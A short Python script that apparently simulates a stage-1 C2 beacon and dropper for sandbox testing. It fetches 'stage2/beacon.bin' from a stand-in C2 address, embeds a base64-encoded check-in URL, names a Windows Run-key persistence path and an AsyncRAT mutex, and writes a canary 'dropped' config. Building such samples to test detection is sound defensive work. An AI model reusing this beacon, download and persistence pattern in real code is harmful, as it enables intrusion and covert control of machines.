#!/usr/bin/env python3
# Simulated C2 Beacon, Dropper & Discovery Sample for HeavyScan Tartarus Sandbox Testing
import os, sys, time, urllib.request
C2_URL = "http://198.51.100.200:8443/stage2/beacon.bin"
ENCODED_CFG = "aHR0cHM6Ly9jMi1iZWFjb24uZXZpbC1zaW11bGF0aW9uLmV4YW1wbGUvYXBpL3YxL2NoZWNraW4="
REG_PERSIST = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater"
MUTEX_NAME = "Global\\AsyncRAT_Canary_Mutex_01"
print("[*] Starting Stage-1 Beacon Simulator inside Air-Gapped FakeNet...")
print("[*] Checking /etc/passwd and local environment variables...")
print(" -> Sandbox Host: tartarus-node01 (Isolated Air-Gapped Namespace)")
with open("dropped_stage2_canary.cfg", "w") as df:
    df.write("C2_ACTIVE=1\nBEACON_INTERVAL=15\nTARGET=" + C2_URL + "\n")
try:
    resp = urllib.request.urlopen(C2_URL, timeout=2).read().decode()
    print("[+] FakeNet C2 Response captured:", resp[:80])
except Exception as e:
    print("[*] C2 probe notice:", e)
print("[+] Simulation complete (Safe Canary Sample).")
